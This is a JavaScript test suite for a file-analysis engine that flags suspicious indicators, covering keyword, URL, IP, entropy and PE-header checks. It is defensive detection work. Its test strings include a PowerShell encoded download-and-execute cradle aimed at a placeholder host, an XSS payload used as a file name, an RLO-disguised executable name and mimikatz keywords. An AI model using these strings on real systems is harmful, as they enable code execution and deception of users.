'use strict';
const E = require('../analysis.js'), { assert, T, fakeFile, concat, fakePE, test, done } = require('./helpers.js');
const run = (name, text) => E.analyze(fakeFile(name, typeof text === 'string' ? T(text) : text));
const ids = r => r.indicators.map(i => i.id);
(async () => {
  /* ---- keyword boundaries (false-positive handling) ---- */
  await test('"retrieval(" does not match eval(, but a real eval( does', async () => {
    assert.ok(!ids(await run('a.js', 'function retrieval(x){ return x }\n')).includes('kw-eval('));
    assert.ok(ids(await run('a.js', 'var r = eval(code);\n')).includes('kw-eval('));
  });
  await test('"transom" does not match ransom, but "ransom_note" and "RANSOMWARE" do', async () => {
    assert.ok(!ids(await run('a.txt', 'the transom window was open\n')).includes('kw-ransom'));
    assert.ok(ids(await run('a.txt', 'README_ransom_note\n')).includes('kw-ransom')); assert.ok(ids(await run('b.txt', 'RANSOMWARE detected\n')).includes('kw-ransom'));
  });
  await test('keyword matching is case-insensitive', async () => assert.ok(ids(await run('a.txt', 'run MIMIKATZ now\n')).includes('kw-mimikatz')));
  /* ---- evidence accuracy: every reported offset must point at the matching bytes ---- */
  await test('keyword occurrences report exact byte offsets, counts and surrounding context', async () => {
    const text = 'padding padding\nfirst mimikatz here\nmore padding\nsecond MIMIKATZ there\n', bytes = T(text), r = await run('e.txt', bytes), h = r.strings.hits.find(x => x.term === 'mimikatz');
    assert.strictEqual(h.count, 2); assert.strictEqual(h.occurrences.length, 2);
    for (const o of h.occurrences) { assert.strictEqual(new TextDecoder().decode(bytes.subarray(o.offset, o.offset + 8)).toLowerCase(), 'mimikatz'); assert.ok(/mimikatz/i.test(o.context)); }
    assert.ok(h.occurrences[0].context.includes('first')); assert.ok(h.occurrences[1].context.includes('there'));
  });
  await test('UTF-16LE strings are found and their byte offsets are exact', async () => {
    const wide = Uint8Array.from([...'run mimikatz'].flatMap(c => [c.charCodeAt(0), 0])), bytes = concat([new Uint8Array(37).fill(1), wide, new Uint8Array(8).fill(1)]), r = await run('w.bin', bytes), o = r.strings.hits.find(x => x.term === 'mimikatz').occurrences[0];
    assert.strictEqual(o.enc, 'utf16'); assert.strictEqual(bytes[o.offset], 'm'.charCodeAt(0)); assert.strictEqual(bytes[o.offset + 1], 0);
  });
  await test('occurrence lists are capped but counts stay exact', async () => {
    const r = await run('m.txt', Array.from({ length: 30 }, (_, i) => 'line ' + i + ' mimikatz\n').join('')), h = r.strings.hits.find(x => x.term === 'mimikatz');
    assert.strictEqual(h.count, 30); assert.strictEqual(h.occurrences.length, E.LIMITS.maxOccurrences);
  });
  await test('one indicator per keyword (duplicates are merged)', async () => { const r = await run('d.txt', 'mimikatz\nmimikatz\nmimikatz\n'); assert.strictEqual(ids(r).filter(i => i === 'kw-mimikatz').length, 1); });
  await test('tab characters do not split a string', async () => { const r = await run('t.txt', 'power\tshell mimikatz\tx\n'); assert.strictEqual(r.strings.total, 1); });
  /* ---- URLs ---- */
  await test('every URL on one line is captured, deduplicated and classified', async () => {
    const r = await run('u.txt', 'a http://203.0.113.9/x https://files.badhost.test/p ftp://example.org/a http://www.w3.org/2001/XMLSchema http://10.0.0.5/internal http://evil.onion/z https://files.badhost.test/p\n'), by = Object.fromEntries(r.strings.urlDetails.map(u => [u.url, u]));
    assert.strictEqual(r.strings.urlDetails.length, 6, 'duplicate not double counted'); assert.strictEqual(by['https://files.badhost.test/p'].count, 2);
    assert.strictEqual(by['http://203.0.113.9/x'].kind, 'local'); // TEST-NET documentation range is treated as reserved
    assert.strictEqual(by['http://10.0.0.5/internal'].kind, 'local'); assert.strictEqual(by['http://www.w3.org/2001/XMLSchema'].kind, 'namespace'); assert.strictEqual(by['ftp://example.org/a'].kind, 'example'); assert.strictEqual(by['http://evil.onion/z'].kind, 'onion');
  });
  await test('classifyUrl handles userinfo, ports, IPv6 and garbage', () => {
    assert.strictEqual(E.classifyUrl('http://user:pw@host.test:8080/a').host, 'host.test'); assert.strictEqual(E.classifyUrl('http://8.8.4.4:81/').kind, 'ip'); assert.strictEqual(E.classifyUrl('http://localhost:3000').kind, 'local'); assert.strictEqual(E.classifyUrl('http:///nohost').kind, 'malformed');
  });
  await test('namespace and example URLs do not create a "urls" indicator; an external one does', async () => {
    assert.ok(!ids(await run('x.xml', '<a xmlns="http://schemas.openxmlformats.org/x"/> http://www.w3.org/1999/xhtml http://example.com/a\n')).includes('urls'));
    assert.ok(ids(await run('x.txt', 'visit https://download.somehost.net/setup\n')).includes('urls'));
  });
  await test('a URL with a public IP host creates url-ip-host and is not double counted as a bare IP', async () => {
    const r = await run('i.txt', 'GET http://93.184.216.34/payload\n'); assert.ok(ids(r).includes('url-ip-host')); assert.ok(!ids(r).includes('ipv4'));
  });
  /* ---- IPv4 filtering ---- */
  await test('public IPv4 is flagged; private, reserved, documentation, version-like and malformed values are not', async () => {
    const r = await run('ip.txt', 'c2 93.184.216.34\nlan 192.168.1.20 10.2.3.4 127.0.0.1\ndoc 203.0.113.7\nversion 1.2.3.4 build 10.0.19041.1\nbad 999.1.1.1 and 1.2.3.4.5 and 01.2.3.4\n');
    assert.deepStrictEqual(r.strings.ipDetails.filter(x => x.kind === 'public').map(x => x.ip), ['93.184.216.34']); assert.ok(ids(r).includes('ipv4'));
    const kinds = Object.fromEntries(r.strings.ipDetails.map(x => [x.ip, x.kind])); assert.strictEqual(kinds['192.168.1.20'], 'reserved'); assert.strictEqual(kinds['203.0.113.7'], 'reserved'); assert.strictEqual(kinds['1.2.3.4'], 'version-like'); assert.ok(!('999.1.1.1' in kinds)); assert.ok(!('01.2.3.4' in kinds));
  });
  /* ---- combinations and scoring sanity ---- */
  await test('benign plain text produces no indicators', async () => { const r = await run('n.txt', 'Meeting notes: lunch at noon. Retrieval of the report is complete.\n'); assert.strictEqual(r.indicators.length, 0); assert.strictEqual(r.assessment.tier, 'none'); });
  await test('download + encoded execution strings rank above a lone keyword', async () => {
    const lone = await run('k.txt', 'mentions mimikatz once\n'), combo = await run('c.ps1', 'powershell -EncodedCommand AAA; (New-Object Net.WebClient).DownloadString("http://x.invalid/a"); Invoke-Expression $s\n'); const rank = ['none', 'low', 'moderate', 'elevated', 'high']; assert.ok(rank.indexOf(combo.assessment.tier) > rank.indexOf(lone.assessment.tier));
  });
  /* ---- retention: flagged strings are never crowded out ---- */
  await test('a flagged string at the end of a file with thousands of ordinary strings is still retained', async () => {
    const lines = Array.from({ length: E.LIMITS.maxStrings + 500 }, (_, i) => 'ordinary line number ' + i + '\n').join('') + 'final mimikatz marker\n', r = await run('big.txt', lines);
    assert.ok(r.strings.items.some(s => /mimikatz/.test(s.text)), 'flagged item retained'); assert.ok(r.strings.truncated);
  });
  /* ---- large and hostile inputs ---- */
  await test('25 MB of one printable run completes and yields one string', async () => { const r = await run('huge.txt', new Uint8Array(25 * 1048576).fill(65)); assert.strictEqual(r.strings.total, 1); assert.ok(r.durationMs < 15000, 'took ' + r.durationMs + ' ms'); });
  await test('2 MB of pseudo-random bytes completes with entropy near 8 and no crash', async () => { let x = 12345; const b = Uint8Array.from({ length: 2 << 20 }, () => (x = (x * 1103515245 + 12345) & 0x7fffffff) >> 16 & 255), r = await run('rand.bin', b); assert.ok(r.entropy.overall > 7.9); });
  await test('file names containing markup are kept as inert data and rendered nowhere as HTML by the engine', async () => { const nm = '<img src=x onerror=alert(1)>.txt', r = await run(nm, 'hello\n'); assert.strictEqual(r.file.name, nm); assert.ok(!/<[a-z]/i.test(JSON.stringify(r.checks.map(c => c[0])))); });
  await test('right-to-left override in a file name is flagged', async () => assert.ok(ids(await run('invoice\u202egpj.exe', fakePE())).includes('rlo-name')));
  await test('script-like content is never executed (a throwing payload is simply text)', async () => { globalThis.__pwned = false; await run('x.js', 'globalThis.__pwned = true; throw new Error("boom");\n'); assert.strictEqual(globalThis.__pwned, false); });
  await test('malformed PE header fields (huge section counts / offsets) do not throw', async () => { const b = fakePE(256); const dv = new DataView(b.buffer); dv.setUint16(0x86, 0xffff, true); dv.setUint16(0x94, 0xffff, true); const r = await run('bad.exe', b); assert.ok(r.signature.id === 'pe'); });
  done('evidence.test');
})();
